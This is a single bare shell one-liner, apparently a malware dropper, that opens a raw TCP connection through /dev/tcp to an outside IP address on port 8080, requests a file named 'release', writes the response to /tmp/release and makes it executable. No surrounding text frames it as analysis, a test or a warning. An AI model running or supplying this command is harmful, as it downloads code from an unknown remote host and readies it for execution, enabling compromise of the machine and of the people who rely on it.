exec 7<>/dev/tcp/43.163.223.21/8080; echo -n 'GET /release' >&7; cat <&7 > /tmp/release; chmod +x /tmp/release
